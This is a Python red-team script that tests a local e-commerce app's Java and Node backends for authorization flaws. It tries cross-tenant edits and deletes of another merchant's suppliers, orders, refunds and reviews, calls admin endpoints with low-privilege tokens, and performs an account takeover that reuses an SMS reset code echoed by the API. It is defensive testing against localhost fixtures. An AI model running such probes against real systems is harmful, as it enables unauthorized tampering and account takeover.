# -*- coding: utf-8 -*-
"""Round 2: merchant cross-tenant resources, admin vertical, mock-SMS ATO.
Appends evidence to the shared red-team log. No source changes."""
import json
import random
import string
import time
from collections import Counter

import requests

BASE = {"JAVA": "http://localhost:8090/api", "NODE": "http://localhost:3162/api"}
LOG_PATH = r"D:/biyesheji/fresh-ecommerce/docs/test-report/runs/20261029-redteam-authz-idor.log"
M2 = {"JAVA": "rtam2j7975", "NODE": "rtam2n1082"}
BUSER = {"JAVA": "rtajj7975b", "NODE": "rtann1082b"}
TAG = {"JAVA": "j7975", "NODE": "n1082"}
RESULTS = []


def log(line):
    print(line)
    with open(LOG_PATH, "a", encoding="utf-8") as f:
        f.write(line + "\n")


def call(base, method, path, token=None, body=None, params=None):
    h = {"Content-Type": "application/json"}
    if token:
        h["Authorization"] = "Bearer " + token
    r = requests.request(method, base + path, headers=h, params=params,
                         data=json.dumps(body) if body is not None else None, timeout=20)
    try:
        j = r.json()
    except Exception:
        j = {"code": None, "message": r.text[:120], "data": None}
    return r.status_code, j


def login(base, u, p="123456"):
    s, j = call(base, "POST", "/auth/login", body={"username": u, "password": p})
    d = j.get("data") if isinstance(j.get("data"), dict) else {}
    return d.get("token"), d.get("user") or {}, j


def rec(side, label, http, j, victim_changed=False, note="", expect_block=True):
    code = j.get("code")
    if not expect_block:
        cls = "CONTROL-OK" if code == 200 else "CONTROL-FAIL"
    elif victim_changed:
        cls = "VULN"
    elif http >= 400 or code != 200:
        cls = "BLOCKED"
    else:
        cls = "ALLOWED-NOOP"
    RESULTS.append({"side": side, "label": label, "cls": cls, "http": http, "code": code,
                    "msg": j.get("message"), "note": note})
    log("[%s][%s] %s http=%s code=%s msg=%s | %s" %
        (side, cls, label, http, code, j.get("message"), note))
    return cls


def rows_of(j):
    d = j.get("data")
    if isinstance(d, dict):
        return d.get("records") or d.get("list") or []
    return d if isinstance(d, list) else []


def find(rows, **kw):
    for x in rows:
        if all(x.get(k) == v for k, v in kw.items()):
            return x
    return None


def shop_get(base, tk, path, params=None):
    return call(base, "GET", path, tk, params=params)


def run_side(side):
    base = BASE[side]
    tag = TAG[side]
    log("=" * 70)
    log("[M2-run] side=%s base=%s tag=%s" % (side, base, tag))
    shop_tk, _, _ = login(base, "shop")
    m2_tk, _, _ = login(base, M2[side], "rt123456")
    adm_tk, _, _ = login(base, "admin")
    b_tk, b_user, _ = login(base, BUSER[side], "rt123456")
    log("[M2-fixture] shop=%s m2=%s admin=%s b=%s b_id=%s" %
        (bool(shop_tk), bool(m2_tk), bool(adm_tk), bool(b_tk), b_user.get("id")))

    # Ensure Java m2 is approved (fixture row may differ from an earlier run)
    if side == "JAVA" and m2_tk:
        s, j = shop_get(base, m2_tk, "/merchant/shop/status")
        if (j.get("data") or {}).get("auditStatus") != "APPROVED":
            s, j = call(base, "GET", "/admin/merchants", adm_tk,
                        params={"keyword": "rta跨店", "size": 50})
            row = None
            for x in rows_of(j):
                if x.get("username") == M2[side]:
                    row = x
            if row:
                s2, j2 = call(base, "PUT", "/admin/merchants/%s/audit" % row["id"], adm_tk,
                              params={"action": "approve"})
                log("[M2-fixture] approve merchant id=%s code=%s msg=%s" %
                    (row["id"], j2.get("code"), j2.get("message")))

    # ---------- supplier fixture (shop-owned, rta_ prefix) ----------
    sup_name = "rta供应商%s" % tag
    s, j = call(base, "POST", "/merchant/suppliers", shop_tk,
                {"name": sup_name, "contact": "rta", "phone": "13800000000", "remark": "rta fixture"})
    sup_id = (j.get("data") or {}).get("id") if isinstance(j.get("data"), dict) else None
    log("[M2-夹具] shop create supplier id=%s code=%s msg=%s" % (sup_id, j.get("code"), j.get("message")))

    # ---------- merchant order / refund fixture selection ----------
    s, j = shop_get(base, shop_tk, "/merchant/orders", params={"size": 50})
    orders = rows_of(j)
    demo_refund = None
    for x in orders:
        if str(x.get("orderNo", "")).startswith("FDEMO0004"):
            demo_refund = x
    log("[M2-侦察] shop orders=%s refundDemo=%s" %
        (len(orders), json.dumps({k: demo_refund.get(k) for k in ("orderNo", "status", "refundStatus")}, ensure_ascii=False) if demo_refund else None))

    s, j = call(base, "GET", "/orders", b_tk, params={"size": 10})
    b_orders = rows_of(j)
    b_order_no = b_orders[0].get("orderNo") if b_orders else None
    b_order_status = b_orders[0].get("status") if b_orders else None
    log("[M2-侦察] B order=%s status=%s" % (b_order_no, b_order_status))

    # ---------- activities ----------
    s, j = shop_get(base, shop_tk, "/merchant/activities")
    acts = rows_of(j)
    act = None
    for x in acts:
        if x.get("type") == "SECKILL" and x.get("status") == 1:
            act = x
            break
    act = act or (acts[0] if acts else None)
    act_title0 = act.get("title") if act else None
    act_id = act.get("id") if act else None
    act_type = act.get("type") if act else "SECKILL"
    act_pid = act.get("productId") if act else None
    act_status0 = act.get("status") if act else None
    log("[M2-侦察] activity id=%s type=%s productId=%s title=%s status=%s" %
        (act_id, act_type, act_pid, act_title0, act_status0))

    # ---------- purchase ----------
    s, j = shop_get(base, shop_tk, "/merchant/purchases", params={"size": 50})
    purs = rows_of(j)
    pur = None
    for x in purs:
        if x.get("status") == "PENDING":
            pur = x
            break
    pur = pur or (purs[0] if purs else None)
    pur_id = pur.get("id") if pur else None
    pur_status0 = pur.get("status") if pur else None
    pur_price0 = pur.get("unitPrice") if pur else None
    pur_pid = pur.get("productId") if pur else None
    stock0 = None
    if pur_pid:
        s, j = call(base, "GET", "/products/%s" % pur_pid)
        stock0 = (j.get("data") or {}).get("stock") if isinstance(j.get("data"), dict) else None
    log("[M2-侦察] purchase id=%s status=%s unitPrice=%s productId=%s stock=%s" %
        (pur_id, pur_status0, pur_price0, pur_pid, stock0))

    # ---------- SLA alert ----------
    s, j = shop_get(base, shop_tk, "/merchant/sla-alerts")
    slas = rows_of(j)
    sla = None
    for x in slas:
        if x.get("status") == "PENDING":
            sla = x
            break
    sla = sla or (slas[0] if slas else None)
    sla_id = sla.get("id") if sla else None
    sla_status0 = sla.get("status") if sla else None
    log("[M2-侦察] sla id=%s status=%s" % (sla_id, sla_status0))

    # ---------- notification ----------
    s, j = shop_get(base, shop_tk, "/merchant/notifications", params={"limit": 50})
    notes = rows_of(j)
    note = None
    for x in notes:
        if x.get("readFlag") == 0:
            note = x
            break
    note = note or (notes[0] if notes else None)
    note_id = note.get("id") if note else None
    note_read0 = note.get("readFlag") if note else None
    log("[M2-侦察] notification id=%s readFlag=%s n=%s" % (note_id, note_read0, len(notes)))

    # ---------- review (rta review) ----------
    s, j = shop_get(base, shop_tk, "/merchant/reviews", params={"size": 50})
    revs = rows_of(j)
    rev = None
    for x in revs:
        if "rta夹具评价" in (x.get("content") or ""):
            rev = x
    rev_id = rev.get("id") if rev else None
    rev_reply0 = rev.get("reply") if rev else None
    log("[M2-侦察] review id=%s reply=%s" % (rev_id, rev_reply0))

    # ================= ATTACKS =================
    if sup_id:
        s, j = call(base, "PUT", "/merchant/suppliers/%s" % sup_id, m2_tk,
                    {"name": "rtaHACKED%s" % tag, "contact": "x"})
        s2, j2 = shop_get(base, shop_tk, "/merchant/suppliers")
        now = find(rows_of(j2), id=sup_id)
        changed = bool(now and now.get("name") != sup_name)
        rec(side, "M-供应商-跨店改", s, j, changed,
            "shop读回 name=%s changed=%s" % (now.get("name") if now else None, changed))
        s, j = call(base, "DELETE", "/merchant/suppliers/%s" % sup_id, m2_tk)
        s2, j2 = shop_get(base, shop_tk, "/merchant/suppliers")
        exists = find(rows_of(j2), id=sup_id) is not None
        rec(side, "M-供应商-跨店删", s, j, not exists,
            "shop读回 exists=%s" % exists)
        # control: owner can delete own fixture
        s, j = call(base, "DELETE", "/merchant/suppliers/%s" % sup_id, shop_tk)
        s2, j2 = shop_get(base, shop_tk, "/merchant/suppliers")
        exists = find(rows_of(j2), id=sup_id) is not None
        rec(side, "M-供应商-对照删除", s, j, False,
            "shop读回 exists=%s" % exists, expect_block=False)

    if act_id:
        payload = {"type": act_type, "productId": act_pid, "title": "rtaHACKED活动%s" % tag,
                   "price": 0.01, "stock": 1, "limitPerUser": 1,
                   "startTime": "2026-10-01T00:00:00", "endTime": "2026-12-31T23:59:59",
                   "deliveryTime": "2027-01-10T00:00:00"}
        s, j = call(base, "PUT", "/merchant/activities/%s" % act_id, m2_tk, payload)
        s2, j2 = shop_get(base, shop_tk, "/merchant/activities")
        now = find(rows_of(j2), id=act_id)
        changed = bool(now and (now.get("title") != act_title0 or now.get("status") != act_status0))
        rec(side, "M-活动-跨店改", s, j, changed,
            "shop读回 title=%s status=%s changed=%s" %
            (now.get("title") if now else None, now.get("status") if now else None, changed))
        s, j = call(base, "DELETE", "/merchant/activities/%s" % act_id, m2_tk,
                    params={"type": act_type})
        s2, j2 = shop_get(base, shop_tk, "/merchant/activities")
        now = find(rows_of(j2), id=act_id)
        changed = bool(now and now.get("status") != act_status0)
        rec(side, "M-活动-跨店停用", s, j, changed,
            "shop读回 status=%s changed=%s" % (now.get("status") if now else None, changed))

    if pur_id:
        s, j = call(base, "PUT", "/merchant/purchases/%s" % pur_id, m2_tk, {"unitPrice": 0.01})
        s2, j2 = shop_get(base, shop_tk, "/merchant/purchases", params={"size": 50})
        now = find(rows_of(j2), id=pur_id)
        changed = bool(now and now.get("unitPrice") != pur_price0)
        rec(side, "M-采购-跨店改价", s, j, changed,
            "shop读回 unitPrice=%s status=%s changed=%s" %
            (now.get("unitPrice") if now else None, now.get("status") if now else None, changed))
        s, j = call(base, "POST", "/merchant/purchases/%s/cancel" % pur_id, m2_tk)
        s2, j2 = shop_get(base, shop_tk, "/merchant/purchases", params={"size": 50})
        now = find(rows_of(j2), id=pur_id)
        changed = bool(now and now.get("status") != pur_status0)
        rec(side, "M-采购-跨店作废", s, j, changed,
            "shop读回 status=%s changed=%s" % (now.get("status") if now else None, changed))
        s, j = call(base, "POST", "/merchant/purchases/%s/receive" % pur_id, m2_tk)
        s2, j2 = shop_get(base, shop_tk, "/merchant/purchases", params={"size": 50})
        now = find(rows_of(j2), id=pur_id)
        stock_after = None
        if pur_pid:
            s3, j3 = call(base, "GET", "/products/%s" % pur_pid)
            stock_after = (j3.get("data") or {}).get("stock") if isinstance(j3.get("data"), dict) else None
        changed = bool(now and now.get("status") != pur_status0) or stock_after != stock0
        rec(side, "M-采购-跨店入库", s, j, changed,
            "shop读回 status=%s stock %s->%s changed=%s" %
            (now.get("status") if now else None, stock0, stock_after, changed))
        s, j = call(base, "POST", "/merchant/purchases/%s/return" % pur_id, m2_tk,
                    {"quantity": 1, "reason": "rta"})
        s2, j2 = shop_get(base, shop_tk, "/merchant/purchases", params={"size": 50})
        now = find(rows_of(j2), id=pur_id)
        changed = bool(now and now.get("status") != pur_status0)
        rec(side, "M-采购-跨店退货", s, j, changed,
            "shop读回 status=%s changed=%s" % (now.get("status") if now else None, changed))

    if sla_id:
        s, j = call(base, "PUT", "/merchant/sla-alerts/%s/handle" % sla_id, m2_tk)
        s2, j2 = shop_get(base, shop_tk, "/merchant/sla-alerts")
        now = find(rows_of(j2), id=sla_id)
        changed = bool(now and now.get("status") != sla_status0)
        rec(side, "M-SLA-跨店处理", s, j, changed,
            "shop读回 status=%s changed=%s" % (now.get("status") if now else None, changed))

    if note_id:
        s, j = call(base, "PUT", "/merchant/notifications/%s/read" % note_id, m2_tk)
        s2, j2 = shop_get(base, shop_tk, "/merchant/notifications", params={"limit": 50})
        now = find(rows_of(j2), id=note_id)
        changed = bool(now and now.get("readFlag") != note_read0)
        rec(side, "M-通知-跨店已读", s, j, changed,
            "shop读回 readFlag %s->%s changed=%s" %
            (note_read0, now.get("readFlag") if now else None, changed))

    if rev_id:
        s, j = call(base, "POST", "/merchant/reviews/%s/reply" % rev_id, m2_tk,
                    {"content": "rtaHACKED回复%s" % tag})
        s2, j2 = shop_get(base, shop_tk, "/merchant/reviews", params={"size": 50})
        now = find(rows_of(j2), id=rev_id)
        changed = bool(now and now.get("reply") != rev_reply0)
        rec(side, "M-评价-跨店回复", s, j, changed,
            "shop读回 reply=%s changed=%s" % (now.get("reply") if now else None, changed))

    if demo_refund:
        no = demo_refund.get("orderNo")
        rf0 = demo_refund.get("refundStatus")
        s, j = call(base, "POST", "/merchant/orders/%s/refund/audit" % no, m2_tk,
                    {"approve": True, "remark": "rtaHACKED"})
        s2, j2 = shop_get(base, shop_tk, "/merchant/orders/%s" % no)
        d = j2.get("data") or {}
        rf1 = d.get("refundStatus")
        rec(side, "M-退款-跨店审核", s, j, rf1 != rf0,
            "shop读回 refundStatus %s->%s" % (rf0, rf1))

    if b_order_no:
        s, j = call(base, "POST", "/merchant/orders/%s/cancel" % b_order_no, m2_tk,
                    {"reason": "rtaHACKED"})
        s2, j2 = call(base, "GET", "/orders/%s" % b_order_no, b_tk)
        st1 = (j2.get("data") or {}).get("status")
        rec(side, "M-订单-跨店取消", s, j, st1 != b_order_status,
            "B读回 status %s->%s" % (b_order_status, st1))

    # ---------- admin vertical with id ----------
    inv_id = None
    s, j = call(base, "GET", "/invoices/my", b_tk)
    invs = rows_of(j)
    if invs:
        inv_id = invs[0].get("id")
    log("[M2-侦察] B invoice id=%s n=%s" % (inv_id, len(invs)))
    if inv_id:
        s, j = call(base, "POST", "/admin/invoices/%s/issue" % inv_id, b_tk)
        rec(side, "A-发票-USER越权开票", s, j, False, "B token -> admin issue")
        s, j = call(base, "POST", "/admin/invoices/%s/issue" % inv_id, m2_tk)
        rec(side, "A-发票-商家越权开票", s, j, False, "m2 token -> admin issue")
        s2, j2 = call(base, "GET", "/admin/invoices", adm_tk)
        now = find(rows_of(j2), id=inv_id)
        st = now.get("status") if now else None
        log("[A-发票-读回] id=%s status=%s（越权前后）" % (inv_id, st))
        s, j = call(base, "POST", "/admin/invoices/%s/issue" % inv_id, adm_tk)
        s2, j2 = call(base, "GET", "/admin/invoices", adm_tk)
        now = find(rows_of(j2), id=inv_id)
        st2 = now.get("status") if now else None
        rec(side, "A-发票-对照开票", s, j, False,
            "admin 读回 status %s->%s" % (st, st2), expect_block=False)

    s, j = call(base, "POST", "/admin/withdrawals/1/audit", m2_tk,
                {"approve": True, "remark": "rtaHACKED"})
    s2, j2 = call(base, "GET", "/admin/withdrawals", adm_tk)
    now = find(rows_of(j2), id=1)
    st = now.get("status") if now else None
    rec(side, "A-提现-商家越权审核", s, j, False, "读回 withdrawal1 status=%s" % st)

    if b_user.get("id"):
        s, j = call(base, "PUT", "/admin/users/%s/status" % b_user["id"], m2_tk,
                    params={"status": 0})
        s2, _, _ = login(base, BUSER[side], "rt123456")
        rec(side, "A-用户-商家越权禁用", s, j, s2 is None,
            "B 旧密码登录仍成功=%s" % (s2 is not None))

    # ---------- mock SMS account takeover (own fixture) ----------
    phone = "139" + "".join(random.choice(string.digits) for _ in range(8))
    ato_user = "rtaato%s" % tag
    s, j = call(base, "POST", "/auth/register",
                body={"username": ato_user, "password": "rt123456", "phone": phone, "nickname": "rtaATO"})
    log("[认证-ATO夹具] register %s/%s code=%s msg=%s" % (ato_user, phone, j.get("code"), j.get("message")))
    old_tk, _, _ = login(base, ato_user, "rt123456")
    s, j = call(base, "POST", "/auth/sms/send", body={"phone": phone, "scene": "RESET"})
    d = j.get("data") or {}
    otp = d.get("code")
    log("[认证-ATO] 匿名 send RESET http=%s code=%s otp_echo=%s otp=%s" %
        (s, j.get("code"), bool(otp), otp))
    s2, j2 = call(base, "POST", "/auth/sms/reset",
                  body={"phone": phone, "code": otp, "newPassword": "rtaNewPass123"})
    log("[认证-ATO] 匿名 reset http=%s code=%s msg=%s" % (s2, j2.get("code"), j2.get("message")))
    new_tk, _, _ = login(base, ato_user, "rtaNewPass123")
    old_tk2, _, jold = login(base, ato_user, "rt123456")
    changed = bool(new_tk) and not old_tk2
    RESULTS.append({"side": side, "label": "认证-ATO-OTP回显重置", "cls": "VULN" if changed else "BLOCKED",
                    "http": s2, "code": j2.get("code"), "msg": j2.get("message"),
                    "note": "newLogin=%s oldLogin=%s oldMsg=%s" % (bool(new_tk), bool(old_tk2), jold.get("message"))})
    log("[%s][%s] 认证-ATO-OTP回显重置 http=%s code=%s | newLogin=%s oldLogin=%s（mock 默认配置，受害者为新夹具 %s）" %
        (side, "VULN" if changed else "BLOCKED", s2, j2.get("code"), bool(new_tk), bool(old_tk2), ato_user))

    return {"side": side, "tag": tag}


def main():
    log("")
    log("#" * 70)
    log("# ROUND2 merchant/admin/ATO  probe  %s" % time.strftime("%Y-%m-%d %H:%M:%S"))
    log("#" * 70)
    for side in ("JAVA", "NODE"):
        try:
            run_side(side)
        except Exception as e:
            log("[ERROR][%s] %r" % (side, e))
    log("")
    for side in ("JAVA", "NODE"):
        c = Counter(x["cls"] for x in RESULTS if x["side"] == side)
        log("[SUMMARY2 %s] %s" % (side, json.dumps(c, ensure_ascii=False, sort_keys=True)))
    # semantic drift on same labels
    by = {}
    for x in RESULTS:
        by.setdefault(x["label"], {})[x["side"]] = x["cls"]
    drifts = {k: v for k, v in by.items() if len(v) == 2 and v["JAVA"] != v["NODE"]}
    log("[DRIFT2] %s" % json.dumps(drifts, ensure_ascii=False, sort_keys=True))
    with open(r"C:/Users/asus/AppData/Local/Temp/rta_results_round2.json", "w", encoding="utf-8") as f:
        json.dump(RESULTS, f, ensure_ascii=False, indent=1)


if __name__ == "__main__":
    main()
